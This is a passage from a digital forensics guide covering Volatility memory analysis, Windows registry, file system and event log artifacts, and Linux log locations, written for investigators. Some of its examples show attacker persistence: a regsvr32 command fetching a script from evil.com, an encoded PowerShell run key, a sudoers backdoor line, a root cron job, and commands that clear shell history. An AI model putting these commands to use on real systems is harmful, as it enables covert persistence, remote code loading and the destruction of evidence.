# STEP 9: SSDT HOOKS (ROOTKIT DETECTION)
# ============================================================
# System Service Descriptor Table — rootkits hook these to intercept syscalls
python3 vol.py -f memory.raw windows.ssdt

# Legitimate SSDT entries point into ntoskrnl.exe or win32k.sys
# Entries pointing elsewhere = rootkit hook!


# ============================================================
# STEP 10: USER ASSISTANCE / HANDLES
# ============================================================
# Open handles (files, registry keys, events, mutexes) per process
python3 vol.py -f memory.raw windows.handles --pid 1234

# Mutexes are excellent IOCs — malware uses unique mutex names
# to prevent multiple instances from running simultaneously
# Example: {A8F3BC92-1234-5678-ABCD-EF0123456789}


# ============================================================
# LINUX MEMORY FORENSICS
# ============================================================
# Basic process list
python3 vol.py -f linux_memory.lime linux.pslist

# Bash command history from memory (survives HISTFILE clearing!)
python3 vol.py -f linux_memory.lime linux.bash

# Open files and network connections
python3 vol.py -f linux_memory.lime linux.lsof

# List loaded kernel modules (rootkits often load as kernel modules)
python3 vol.py -f linux_memory.lime linux.lsmod

# Check for hidden kernel modules (in memory but not in lsmod output)
python3 vol.py -f linux_memory.lime linux.check_modules

# Network connections
python3 vol.py -f linux_memory.lime linux.netstat

# Process environment variables (may contain secrets, C2 info)
python3 vol.py -f linux_memory.lime linux.envars --pid 1234
```

### Memory Forensics Artifact Map

```
+------------------------------------------------------------------+
|                    MEMORY FORENSICS ARTIFACT MAP                 |
+------------------------------------------------------------------+
|                                                                  |
|  KERNEL SPACE (Protected, Ring 0)                                |
|  +------------------------------------------------------------+  |
|  |  NTOSKRNL.EXE / VMLINUZ                                   |  |
|  |  +------------------+  +------------------+               |  |
|  |  | SSDT             |  | EPROCESS List    |               |  |
|  |  | (Syscall table)  |  | (All processes)  |               |  |
|  |  | Rootkits hook    |  | Rootkits unhook  |               |  |
|  |  | these entries    |  | from this list   |               |  |
|  |  +------------------+  +------------------+               |  |
|  |                                                            |  |
|  |  +------------------+  +------------------+               |  |
|  |  | Network Stack    |  | File System Cache|               |  |
|  |  | (connections)    |  | (open files)     |               |  |
|  |  +------------------+  +------------------+               |  |
|  +------------------------------------------------------------+  |
|                                                                  |
|  USER SPACE (Processes, Ring 3)                                  |
|  +------------------------------------------------------------+  |
|  |                                                            |  |
|  |  LEGITIMATE PROCESS          COMPROMISED PROCESS           |  |
|  |  +-------------------+       +-------------------+         |  |
|  |  | explorer.exe      |       | explorer.exe      |         |  |
|  |  | +---------------+ |       | +---------------+ |         |  |
|  |  | | Loaded DLLs   | |       | | Loaded DLLs   | |         |  |
|  |  | | kernel32.dll  | |       | | kernel32.dll  | |         |  |
|  |  | | user32.dll    | |       | | user32.dll    | |         |  |
|  |  | +---------------+ |       | | INJECTED.dll  | | <-EVIL  |  |
|  |  | | Heap          | |       | +---------------+ |         |  |
|  |  | | (data)        | |       | | Heap          | |         |  |
|  |  | +---------------+ |       | | +===========+ | |         |  |
|  |  | | Stack         | |       | | |SHELLCODE  | | | <-EVIL  |  |
|  |  | +---------------+ |       | | |RWX Memory | | |         |  |
|  |  +-------------------+       | | +===========+ | |         |  |
|  |                               | +---------------+ |         |  |
|  |                               +-------------------+         |  |
|  |                                                            |  |
|  |  KEY: RWX = Read+Write+Execute memory = RED FLAG           |  |
|  |  Legitimate code: RX only (read+execute)                   |  |
|  |  Data: RW only (read+write)                                |  |
|  |  RWX or self-modifying = suspicious                        |  |
|  +------------------------------------------------------------+  |
|                                                                  |
|  LSASS.EXE (Special Target)                                      |
|  +------------------------------------------------------------+  |
|  | Contains: NTLM hashes, Kerberos tickets, plaintext creds  |  |
|  | Mimikatz target: sekurlsa::logonpasswords                  |  |
|  | Protect with: Credential Guard, PPL (Protected Process)    |  |
|  | Forensic value: shows what credentials were in use         |  |
|  +------------------------------------------------------------+  |
+------------------------------------------------------------------+
```

### Common Malware Patterns in Memory

**Process Hollowing (Process Replacement)**

The attacker:
1. Creates a legitimate process (e.g., svchost.exe) in suspended state
2. Unmaps (hollows out) the legitimate executable from memory
3. Writes malicious code into the now-empty memory space
4. Resumes the process

In Volatility: `windows.pstree` shows normal parent-child. `windows.malfind` finds the RWX memory regions. `windows.procdump` extracts the hollowed process and reveals the malicious code.

**DLL Injection**

The attacker writes a malicious DLL to disk, then forces a legitimate process to load it using `CreateRemoteThread` + `LoadLibrary`. The malicious code now runs inside (e.g.) explorer.exe with its permissions.

Detection: `windows.dlllist --pid <explorer_pid>` shows unexpected DLLs loaded from unusual paths.

**Reflective DLL Injection**

More sophisticated — the DLL never touches disk. It is loaded directly from memory. The malicious DLL contains its own loader code.

Detection: `windows.malfind` finds memory regions with MZ headers (executable content) in regions that are not backed by files on disk. This is the smoking gun.

**Shellcode Injection**

Raw assembly code (no DLL structure) injected into a remote process. Often used as a first stage before loading a full DLL.

Detection: `windows.malfind` finds small RWX memory regions without MZ headers — these are often shellcode stubs.

---

---

## 4. Windows Forensics

### Why Windows Forensics Is Different

Windows is the dominant enterprise operating system, which makes it both the primary target for attackers and the primary subject of forensic investigations. Windows is also remarkably generous to forensic analysts — it logs, caches, and indexes an enormous amount of information about user activity, program execution, and system changes. Attackers who do not actively cover their tracks leave a rich trail.

The challenge is knowing **where to look** and **how to interpret** what you find. This section covers every major Windows forensic artifact location.

### The Windows Registry — A Goldmine

The registry is a hierarchical database that stores configuration settings, user activity, and system state. For forensic analysts, it is one of the richest sources of evidence on the system.

**Registry Structure**

```
+----------------------------------------------------------+
|              WINDOWS REGISTRY STRUCTURE                  |
+----------------------------------------------------------+
|                                                          |
|  HKEY_LOCAL_MACHINE (HKLM)                               |
|  - System-wide settings                                  |
|  - Stored in: C:\Windows\System32\config\                |
|    + SYSTEM hive file                                    |
|    + SOFTWARE hive file                                  |
|    + SAM hive file (local accounts, hashed passwords)    |
|    + SECURITY hive file (audit policy, cached creds)     |
|                                                          |
|  HKEY_CURRENT_USER (HKCU) = HKEY_USERS\<SID>            |
|  - Per-user settings for logged-in user                  |
|  - Stored in: C:\Users\<username>\NTUSER.DAT             |
|                                                          |
|  HKEY_USERS (HKU)                                        |
|  - All user profiles loaded in memory                    |
|  - Each user has their SID as a subkey                   |
|                                                          |
|  HKEY_CLASSES_ROOT (HKCR)                                |
|  - File type associations, COM object registrations      |
|  - Merge of HKLM\SOFTWARE\Classes and HKCU\...           |
|                                                          |
|  HKEY_CURRENT_CONFIG (HKCC)                              |
|  - Current hardware profile                              |
+----------------------------------------------------------+
```

**Key Registry Artifacts for Forensics**

**1. User Account Information**

```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList

What it tells you:
- Every user account that has ever logged in
- SID (Security Identifier) for each account
- Path to user's profile directory
- Time of first login (ProfileLoadTimeDiff)

Why it matters:
- Shows attacker-created accounts
- Maps SIDs in event logs to usernames
- Shows if profile was recently created (new persistence account)

Example value:
Key: S-1-5-21-3623811015-3361044348-30300820-1013
Value: ProfileImagePath = C:\Users\backdoor_user
```

**2. Persistence — Run Keys**

These registry keys cause programs to run automatically when a user logs in. Primary attacker persistence mechanism #1.

```
# Per-user startup (runs as that user):
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Run
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\RunOnce

# System-wide startup (runs as SYSTEM):
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx

# 64-bit processes on 64-bit Windows:
HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run

# What attackers put here:
"WindowsUpdater" = "C:\Users\Public\update.exe"
"AdobeFlashSync" = "powershell.exe -enc <base64payload>"
"GoogleChromeUpdate" = "regsvr32 /s /n /u /i:http://evil.com/payload.sct scrobj.dll"

# How to view (on live system):
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
# Or use Autoruns.exe from Sysinternals (best tool for this)
```

**3. Services — Attacker Persistence Mechanism #2**

```
HKLM\SYSTEM\CurrentControlSet\Services

Each service has a subkey with:
- ImagePath: the executable being run
- Start: 2=Automatic, 3=Manual, 4=Disabled
- Type: 1=Kernel driver, 16=Win32 own process, 32=Win32 shared process

Attacker pattern:
Key: HKLM\SYSTEM\CurrentControlSet\Services\WindowsDefenderUpdate
ImagePath: C:\Windows\Temp\svcupdate.exe
Start: 2 (automatic = runs on boot)
DisplayName: Windows Defender Update Service (convincing fake name)

Forensic command:
sc query type= all state= all
# Or parse with RegRipper or RECmd.exe
```

**4. USB Device History**

```
HKLM\SYSTEM\CurrentControlSet\Enum\USBSTOR

Shows every USB storage device ever connected:
- Device type, vendor, product, version
- Serial number (unique per device)
- Last connected timestamp (in linked key's LastWrite time)
- Drive letter assigned (in MountedDevices)

HKLM\SYSTEM\MountedDevices
- Maps volume GUIDs to drive letters
- Correlates USB devices to drive letters

HKLM\SOFTWARE\Microsoft\Windows Portable Devices\Devices
- Friendly device names

Example:
Key: Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP\0012345678&0
This tells you: Kingston DataTraveler USB, serial 0012345678

Cross-reference with:
- Event ID 6416 (new external device) in System log
- setupapi.dev.log (C:\Windows\inf\setupapi.dev.log) - exact timestamps
```

**5. Recently Opened Files**

```
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs

Organized by file extension:
- RecentDocs\.pdf = recently opened PDFs
- RecentDocs\.docx = recently opened Word docs
- RecentDocs (root) = most recently opened regardless of type

Each entry is binary data encoding filename + MRU (Most Recently Used) order.
Parse with: RegRipper (recentdocs.pl plugin), Registry Explorer

Why forensically valuable:
- Shows files accessed even if deleted afterward
- Timestamps correlate with user activity
- Shows exfiltration prep (attacker collecting files before stealing)
```

**6. UserAssist — GUI Program Execution**

```
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\
{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\Count  (Applications)
{F4E57C4B-2036-45F0-A9AB-443BCFE33D9F}\Count  (Shortcuts)

IMPORTANT: Keys are ROT13 encoded!
ROT13 decode: A->N, B->O, C->P, ... Z->M (shift by 13)

Example encoded: HRZR_HVGNYXVAT.EKR
ROT13 decode:    UEME_UITALKING.EXE = explorer shortcut

Each entry contains:
- Run count (how many times executed)
- Last execution time (FILETIME format)
- Focus count (how many times window was in focus)

Tool: UserAssist by Didier Stevens (free, decodes ROT13 automatically)
      RegRipper userassist plugin
      Registry Explorer (Eric Zimmermann)

Why valuable:
- Proves a specific program was executed by this user account
- Timestamps pin when it was run
- Run count shows frequency of use
```

**7. ShimCache / AppCompatCache — EVERY Program That Ran**

```
HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache\AppCompatCache

The Application Compatibility Cache (ShimCache) records metadata about 
executables that were run on the system.

Contents:
- Full file path of every executable that ran
- Last modification time of the executable file
- File size
- (Windows XP only: execution flag)

CRITICAL LIMITATION: ShimCache records programs that were RUN on the system.
On Windows 7+, it records programs that EXIST on the system even if not run.
The execution flag was removed. Context matters.

Tool: AppCompatCacheParser.exe (Eric Zimmermann)
      ShimCacheParser.py (Mandiant)

AppCompatCacheParser.exe -f SYSTEM --csv C:\output\ --csvf shimcache.csv

Example output:
LastModifiedTimeUTC,Path,Executed
2024-01-15 14:23:11,C:\Users\user\AppData\Local\Temp\abc123.exe,Yes
2024-01-15 14:23:55,C:\Windows\System32\cmd.exe,Yes
2024-01-15 14:24:02,C:\Users\user\AppData\Roaming\update.exe,Yes

Why it matters:
- Even if attacker deletes the malware file, ShimCache may retain the path
- Timestamps help build execution timeline
- Path reveals staging locations (Temp, AppData, Public)
```

**8. Amcache.hve — SHA1 Hashes of Executed Programs**

```
C:\Windows\AppCompat\Programs\Amcache.hve

Amcache is a separate hive file (not part of the main registry).
It records:
- SHA1 hash of every executed program
- Full path of the executable
- First execution timestamp
- File size, company name, product name
- Publisher information

GOLD: The SHA1 hash lets you:
1. Look up file on VirusTotal without needing the actual file
2. Prove a specific binary (not just a filename) was executed
3. Identify malware even if attacker changed the filename

Tool: AmcacheParser.exe (Eric Zimmermann)
AmcacheParser.exe -f Amcache.hve --csv C:\output\

Example output:
SHA1: da39a3ee5e6b4b0d3255bfef95601890afd80709
FullPath: C:\Users\Public\Downloads\notmalware.exe
FileDescription: (blank — attacker didn't compile with version info)
CompanyName: (blank)
```

**9. BAM/DAM — Background Activity Monitor**

```
HKLM\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings\<SID>
HKLM\SYSTEM\CurrentControlSet\Services\dam\State\UserSettings\<SID>

BAM (Background Activity Moderator) and DAM (Desktop Activity Moderator) 
track execution with timestamps for power management purposes.

What they record:
- Full path of executed program
- LAST execution timestamp (unlike ShimCache which records file modification time)
- Keyed by user SID (so you know WHICH USER ran it)

This is forensically powerful because:
1. It is per-user (not system-wide)
2. It records EXECUTION time (not file modification time)
3. It persists after file deletion

Tool: Parse with Registry Explorer or RegRipper

Example:
Key: HKLM\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings\S-1-5-21-...-1001
Value: \Device\HarddiskVolume3\Users\jsmith\AppData\Local\Temp\beacon.exe
Data: 2024-03-15 02:34:11 UTC (timestamp of last execution)
```

**10. MRU Lists Across the Registry**

```
Most Recently Used lists appear throughout the registry:

Run dialog history:
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU

OpenSave dialog history:
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\OpenSavePidlMRU

Map Network Drive:
NTUSER.DAT\Software\Microsoft\Windows NT\CurrentVersion\Network\Persistent Connections

Last visited files dialog:
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\LastVisitedPidlMRU

Typed URLs (Internet Explorer / Edge Legacy):
NTUSER.DAT\Software\Microsoft\Internet Explorer\TypedURLs

Network locations visited:
NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths
```

---

### Windows File System Artifacts

**The Master File Table ($MFT)**

```
LOCATION: C:\$MFT (hidden system file, root of NTFS volume)

The MFT is the complete map of the file system. Every file and directory
on an NTFS volume has at least one record in the MFT. Think of it as a 
database where every row = one file.

Each MFT record contains:
- File name
- File size
- Four timestamps (MACB):
  - $STANDARD_INFORMATION: Modified, Accessed, Created, MFT Entry Changed
  - $FILE_NAME: Modified, Accessed, Created, MFT Entry Changed (harder to fake)
- Parent directory reference (so you can reconstruct directory structure)
- File content (for small files, stored directly in MFT record = "resident")
- Data attribute (pointer to clusters on disk for large files)
- Is the file marked deleted? (bit flag — but data may still be recoverable!)

FORENSIC GOLD: 
- MFT retains records for deleted files (marked as available for reuse)
- Until that space is reused, deleted file metadata persists
- File content may still exist in unallocated clusters

TOOLS:
MFTECmd.exe -f C:\$MFT --csv C:\output\ --csvf mft_output.csv
# Eric Zimmermann's tool — fastest MFT parser
# Output: every file with all timestamps, sizes, paths

# On Kali/BlackArch:
analyzeMFT.py -f image.E01::$MFT -o mft_output.csv
```

**Timestamp Manipulation (Timestomping)**

```
+----------------------------------------------------------+
|              TIMESTAMP MANIPULATION DETECTION            |
+----------------------------------------------------------+
|                                                          |
|  NORMAL TIMESTAMPS (consistent):                         |
|  $STANDARD_INFORMATION Created:  2024-01-15 10:23:11    |
|  $FILE_NAME Created:             2024-01-15 10:23:11    |
|  (These two match = normal)                              |
|                                                          |
|  TIMESTOMPED FILE (attacker modified $SI times):         |
|  $STANDARD_INFORMATION Created:  2019-01-01 00:00:00    |
|  $FILE_NAME Created:             2024-03-15 02:34:11    |
|  (Mismatch! $FN is harder to modify = reveals truth)    |
|                                                          |
|  Red flags for timestomping:                             |
|  - Timestamp exactly midnight: 00:00:00.000              |
|  - Timestamp before OS install date                      |
|  - $SI and $FN timestamps disagree                       |
|  - Nanoseconds all zeros (tools often miss this)         |
|  - File creation before its parent directory creation    |
+----------------------------------------------------------+
```

**The $UsnJrnl (Change Journal)**

```
LOCATION: C:\$Extend\$UsnJrnl:$J

The USN (Update Sequence Number) Journal is a log of EVERY file system 
change: files created, modified, renamed, deleted.

Each entry contains:
- USN (sequential number)
- Timestamp of change
- Filename
- Parent directory file reference
- Reason codes: FILE_CREATE, FILE_DELETE, DATA_OVERWRITE, RENAME_NEW_NAME, etc.

FORENSIC VALUE:
- Even after a file is deleted, the deletion event remains in the journal
- Shows attacker staging: file created in Temp, executed, then deleted
- Reveals file renaming (malware often renames itself after execution)
- Journal entries persist even after MFT records are overused

TOOL:
MFTECmd.exe -f '$UsnJrnl_$J' --csv C:\output\ --csvf usnjrnl.csv

Example output:
Timestamp,Name,UpdateReasons,FullPath
2024-03-15 02:31:44.000,beacon.exe,FileCreate,C:\Users\Public\Downloads\beacon.exe
2024-03-15 02:34:11.000,beacon.exe,FileCreate DataExtend,C:\Users\Public\Downloads\beacon.exe
2024-03-15 02:36:55.000,beacon.exe,FileDelete,C:\Users\Public\Downloads\beacon.exe
# File created, executed (size changed), then deleted — all recorded!
```

**Prefetch Files — Proof of Execution**

```
LOCATION: C:\Windows\Prefetch\*.pf
FORMAT: <PROGRAMNAME>-<HASH>.pf

Windows caches execution information for frequently run programs to speed
up loading. Each .pf file records:
- Program name and full path
- Last run time
- Up to 8 previous run times (Windows 8+)
- Run count (how many times executed)
- Directories and files accessed within ~10 seconds of launch
- Volume information (where the executable was loaded from)

FORENSIC SIGNIFICANCE:
1. Proves a program was executed (not just present)
2. Provides timestamp of execution
3. Lists files the program accessed (shows what data was touched)
4. Persists even if original executable is deleted

Note: Prefetch is DISABLED on servers by default (Windows Server 2008+)
Enable with: reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v EnablePrefetcher /t REG_DWORD /d 3 /f

EXAMPLE PREFETCH FILE:
C:\Windows\Prefetch\MIMIKATZ.EXE-8B7B9A5C.pf
- Name: MIMIKATZ.EXE (already suspicious!)
- Hash: 8B7B9A5C (hash of path from which it was run)
- Last Run: 2024-03-15 02:35:22 UTC
- Run Count: 1
- Files accessed: C:\Windows\System32\lsass.exe (accessed LSASS!)

TOOL: PECmd.exe -f "MIMIKATZ.EXE-8B7B9A5C.pf"
      PECmd.exe -d C:\Windows\Prefetch\ --csv C:\output\

# On Kali/BlackArch:
prefetch-tool.py C:\Windows\Prefetch\
```

**Jump Lists**

```
LOCATION: 
C:\Users\<username>\AppData\Roaming\Microsoft\Windows\Recent\AutomaticDestinations\
C:\Users\<username>\AppData\Roaming\Microsoft\Windows\Recent\CustomDestinations\

Jump Lists are the "Recent Files" lists that appear when you right-click
taskbar icons. They are stored per-application in binary format.

Each entry contains:
- Full path to recently accessed file
- Access timestamps
- Volume information (drive letter, volume name, serial number)
- File size at time of access
- Network share info if file was on network

FORENSIC VALUE:
- Shows recently accessed files organized by which application accessed them
- Persists even after files are deleted
- Volume serial numbers can link to specific USB drives
- Network paths reveal accessed shares

FILE NAMING:
AutomaticDestinations: <AppID>.automaticDestinations-ms
CustomDestinations: <AppID>.customDestinations-ms

AppID lookup: https://dfir.blog/jump-list-app-ids/

TOOL: JLECmd.exe -d "C:\Users\jsmith\AppData\Roaming\Microsoft\Windows\Recent\AutomaticDestinations\" --csv C:\output\
```

**LNK Files (Shortcuts)**

```
LOCATION: 
C:\Users\<username>\AppData\Roaming\Microsoft\Windows\Recent\*.lnk
Desktop: C:\Users\<username>\Desktop\*.lnk

LNK files are Windows Shell Link files (shortcuts). Windows creates them 
automatically when a file is opened.

Contents:
- Full path to the target file
- Creation, modification, access timestamps of the LINK FILE
- Creation, modification, access timestamps of the TARGET FILE
- File size of target
- Volume serial number (links to specific drive)
- Machine identifier (NetBIOS name of machine where file was opened)
- Network share path (if file was on a share)

FORENSIC VALUE:
- Even if target file is deleted, LNK persists with its metadata
- Timestamps of BOTH the link AND target are stored
- Machine ID can reveal files accessed from another machine
- Volume serial number can link to specific USB drive

TOOL: LECmd.exe -f "suspicious.lnk"
      LECmd.exe -d "C:\Users\jsmith\AppData\Roaming\Microsoft\Windows\Recent\" --csv C:\output\

Example output:
Header
  TargetFilePath: E:\Sensitive_Docs\payroll_2024.xlsx
  TargetCreated:  2024-03-14 09:12:33 UTC
  TargetModified: 2024-03-14 09:12:33 UTC
  TargetAccessed: 2024-03-15 03:15:44 UTC  <-- when attacker opened it
  VolumeSerialNumber: 0x12345678           <-- links to specific USB drive
  FileSize: 2,485,760 bytes (2.3 MB)
```

**Windows Event Logs (EVTX)**

```
LOCATION: C:\Windows\System32\winevt\Logs\*.evtx

Key event log files:
- Security.evtx        (logons, privilege use, object access)
- System.evtx          (system events, service installs)
- Application.evtx     (application events)
- Microsoft-Windows-PowerShell%4Operational.evtx  (PowerShell activity)
- Microsoft-Windows-Sysmon%4Operational.evtx      (if Sysmon installed)
- Microsoft-Windows-TaskScheduler%4Operational.evtx (scheduled tasks)
- Microsoft-Windows-WinRM%4Operational.evtx        (WinRM activity)
- Microsoft-Windows-TerminalServices-*.evtx        (RDP sessions)
```

**Critical Windows Event IDs**

```
+--------------------------------------------------------------+
|              CRITICAL WINDOWS EVENT IDs                      |
+--------------------------------------------------------------+
|                                                              |
|  AUTHENTICATION & LOGON                                      |
|  4624 - Successful logon                                     |
|         Logon Type 2  = Interactive (keyboard)               |
|         Logon Type 3  = Network (file share, SMB)            |
|         Logon Type 4  = Batch (scheduled task)               |
|         Logon Type 5  = Service logon                        |
|         Logon Type 7  = Unlock (screen saver)                |
|         Logon Type 8  = NetworkCleartext (FTP, IIS basic)    |
|         Logon Type 9  = NewCredentials (runas /netonly)      |
|         Logon Type 10 = RemoteInteractive (RDP!)             |
|         Logon Type 11 = CachedInteractive (offline logon)    |
|  4625 - Failed logon (wrong password / locked account)       |
|  4634 - Account logoff                                       |
|  4647 - User-initiated logoff                                |
|  4648 - Logon with explicit credentials (runas)              |
|  4672 - Special privileges assigned (admin logon)            |
|  4776 - NTLM credential validation                           |
|                                                              |
|  ACCOUNT MANAGEMENT                                          |
|  4720 - User account created                                 |
|  4722 - User account enabled                                 |
|  4723 - Password change attempt                              |
|  4724 - Password reset by admin                              |
|  4725 - User account disabled                                |
|  4726 - User account deleted                                 |
|  4728 - Member added to security group                       |
|  4732 - Member added to local group                          |
|  4756 - Member added to universal group                      |
|                                                              |
|  PRIVILEGE ESCALATION                                        |
|  4673 - Privileged service called                            |
|  4674 - Privileged operation                                 |
|  4688 - New process created (cmd.exe, powershell.exe, etc)   |
|  4689 - Process terminated                                   |
|  4697 - Service installed (malware installs as service)      |
|                                                              |
|  REMOTE ACCESS                                               |
|  4778 - Session reconnected to Window Station (RDP reconnect)|
|  4779 - Session disconnected from Window Station             |
|  1149 - TerminalServices: Remote Desktop auth success        |
|  21   - TerminalServices: Logon success (in RDP log)         |
|  24   - TerminalServices: Session disconnect                  |
|  25   - TerminalServices: Session reconnect                   |
|                                                              |
|  OBJECT ACCESS & AUDIT                                       |
|  4663 - File accessed (requires file auditing enabled)       |
|  4656 - Object access requested                              |
|  4660 - Object deleted                                       |
|  5140 - Network share access (\\server\share)                |
|  5145 - Network share file access                            |
|                                                              |
|  POWERSHELL                                                  |
|  4103 - PowerShell pipeline execution (module logging)       |
|  4104 - PowerShell script block logging (captures all PS)    |
|  400  - PowerShell engine started                            |
|                                                              |
|  SCHEDULED TASKS                                             |
|  4698 - Scheduled task created                               |
|  4699 - Scheduled task deleted                               |
|  4700 - Scheduled task enabled                               |
|  4702 - Scheduled task updated                               |
|                                                              |
|  SYSTEM                                                      |
|  7034 - Service crashed unexpectedly                         |
|  7035 - Service sent start/stop control                      |
|  7036 - Service started or stopped                           |
|  7045 - New service installed                                |
|  1102 - Audit log cleared (MAJOR RED FLAG)                   |
|  104  - System log cleared                                   |
+--------------------------------------------------------------+
```

**Tools for Windows Event Log Analysis**

```bash
# EvtxECmd — Eric Zimmermann's EVTX parser (Windows)
EvtxECmd.exe -f Security.evtx --csv C:\output\ --csvf security.csv
EvtxECmd.exe -d C:\Windows\System32\winevt\Logs\ --csv C:\output\

# Filter for specific event IDs:
EvtxECmd.exe -f Security.evtx --csv C:\output\ --inc 4624,4625,4648,4672

# Timeline with log2timeline (Kali/BlackArch):
log2timeline.py --output output.plaso --storage-file timeline.plaso \
    --artifact WindowsEventLogs /path/to/evidence/

# Convert to CSV and sort:
psort.py -o l2tcsv -w timeline.csv timeline.plaso
sort -t, -k1 timeline.csv | head -100

# On Kali, view EVTX files:
python3 -m evtx.scripts.evtx_dump Security.evtx | less

# chainsaw — fast EVTX analysis with Sigma rules (Kali/BlackArch):
chainsaw hunt C:\Windows\System32\winevt\Logs\ \
    --sigma sigma/ \
    --mapping mappings/sigma-event-logs-all.yml \
    --output results/

# hayabusa — EVTX analysis with threat hunting rules (Windows/Linux):
./hayabusa-2.x.x-lin-x64-musl scan \
    --directory /path/to/evtx/ \
    --output results.csv \
    --profile verbose
```

**Browser History (SQLite Databases)**

```
Chrome:
C:\Users\<user>\AppData\Local\Google\Chrome\User Data\Default\History
C:\Users\<user>\AppData\Local\Google\Chrome\User Data\Default\Downloads

Firefox:
C:\Users\<user>\AppData\Roaming\Mozilla\Firefox\Profiles\<profile>\places.sqlite
C:\Users\<user>\AppData\Roaming\Mozilla\Firefox\Profiles\<profile>\downloads.sqlite

Edge (Chromium):
C:\Users\<user>\AppData\Local\Microsoft\Edge\User Data\Default\History

All are SQLite databases — query with sqlite3:
sqlite3 History "SELECT url, title, last_visit_time, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 50;"

# Chrome timestamps are microseconds since 1601-01-01
# Convert: SELECT datetime(last_visit_time/1000000-11644473600, 'unixepoch') as visit_time, url FROM urls;

BrowsingHistoryView (NirSoft) — GUI tool for all browsers on Windows
```

---

## 5. Linux Forensics

### Why Linux Forensics Requires Different Thinking

Linux is the dominant server operating system — most web servers, databases, and cloud infrastructure runs on Linux. When a Linux server is compromised, the forensic approach differs from Windows in important ways:

- **More flexible logging**: Log locations vary by distribution (Ubuntu vs CentOS vs Debian)
- **Less structured history**: Bash history can be easily cleared or disabled
- **Kernel-level visibility**: Linux provides rich information in /proc but it is volatile
- **Filesystem differences**: ext4, XFS, Btrfs behave differently; fewer built-in audit artifacts than NTFS
- **Root is god**: A root-level compromise means the attacker can modify anything, including logs

### Linux Log Files — The Primary Evidence Source

```
+----------------------------------------------------------+
|              LINUX LOG LOCATIONS BY DISTRO               |
+----------------------------------------------------------+
|                                                          |
|  AUTHENTICATION LOGS                                     |
|  Ubuntu/Debian: /var/log/auth.log                        |
|  RHEL/CentOS:   /var/log/secure                          |
|                                                          |
|  Contents:                                               |
|  - SSH login attempts (success and failure)              |
|  - sudo command usage                                    |
|  - PAM authentication events                             |
|  - su (switch user) events                               |
|  - cron job execution                                    |
|                                                          |
|  SYSTEM LOGS                                             |
|  Ubuntu/Debian: /var/log/syslog                          |
|  RHEL/CentOS:   /var/log/messages                        |
|  Systemd:       journalctl (binary format)               |
|                                                          |
|  KERNEL LOGS                                             |
|  /var/log/kern.log (Ubuntu/Debian)                       |
|  dmesg output                                            |
|  journalctl -k (kernel messages)                         |
|                                                          |
|  WEB SERVER LOGS                                         |
|  Apache: /var/log/apache2/access.log                     |
|          /var/log/apache2/error.log                      |
|  Nginx:  /var/log/nginx/access.log                       |
|          /var/log/nginx/error.log                        |
|                                                          |
|  DATABASE LOGS                                           |
|  MySQL:      /var/log/mysql/error.log                    |
|  PostgreSQL: /var/log/postgresql/postgresql-*.log        |
|                                                          |
|  MAIL LOGS                                               |
|  Postfix: /var/log/mail.log                              |
+----------------------------------------------------------+
```

**Reading auth.log — What Attackers Leave Behind**

```bash
# Failed SSH login attempts (brute force):
grep "Failed password" /var/log/auth.log | head -20
# Output:
# Mar 15 02:11:03 server sshd[12345]: Failed password for root from 185.220.101.45 port 52341 ssh2
# Mar 15 02:11:04 server sshd[12346]: Failed password for root from 185.220.101.45 port 52342 ssh2
# (thousands of these = brute force)

# Successful SSH logins:
grep "Accepted password\|Accepted publickey" /var/log/auth.log
# Accepted publickey for jsmith from 192.168.1.50 port 51234 ssh2
# Accepted password for root from 185.220.101.45 port 52399 ssh2  <-- RED FLAG: root login from external IP

# sudo usage:
grep "sudo:" /var/log/auth.log
# jsmith : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash  <-- dropped to root shell from /tmp!

# New user creation:
grep "useradd\|adduser" /var/log/auth.log
# useradd[4521]: new user: name=backdoor, UID=0, GID=0  <-- UID=0 means ROOT level account!

# SSH keys used (accepted publickey shows key fingerprint):
grep "Accepted publickey" /var/log/auth.log
# Shows fingerprint of key used — compare against authorized_keys
```

**Critical Linux Artifact Locations**

```
/etc/passwd
- All user accounts (name, UID, GID, home dir, shell)
- UID 0 = root-level privilege (normal only for root)
- Shell /bin/bash = interactive account
- Shell /sbin/nologin or /bin/false = service account (should not login)
- NEW accounts created by attacker visible here

/etc/shadow
- Hashed passwords (readable only by root)
- Account expiry information
- Password last changed date
- If attacker set a new password, the timestamp changes

/etc/sudoers and /etc/sudoers.d/
- Who can run sudo and with what commands
- Backdoor entry: "backdoor ALL=(ALL) NOPASSWD: ALL"
  = backdoor user can run anything as root without password

/etc/crontab
/etc/cron.d/*           (system cron jobs)
/var/spool/cron/*       (per-user cron jobs)
/etc/cron.hourly/       (scripts run every hour)
/etc/cron.daily/        (scripts run daily)

Cron persistence example (attacker):
# In /etc/cron.d/update:
* * * * * root /tmp/.update >/dev/null 2>&1
# Every minute, root runs /tmp/.update silently

/root/.bash_history
~/.bash_history
- Command history for each user
- Easily deleted: history -c && rm ~/.bash_history
- Or disabled: export HISTFILESIZE=0
- But: memory forensics (Volatility linux.bash) can recover even cleared history
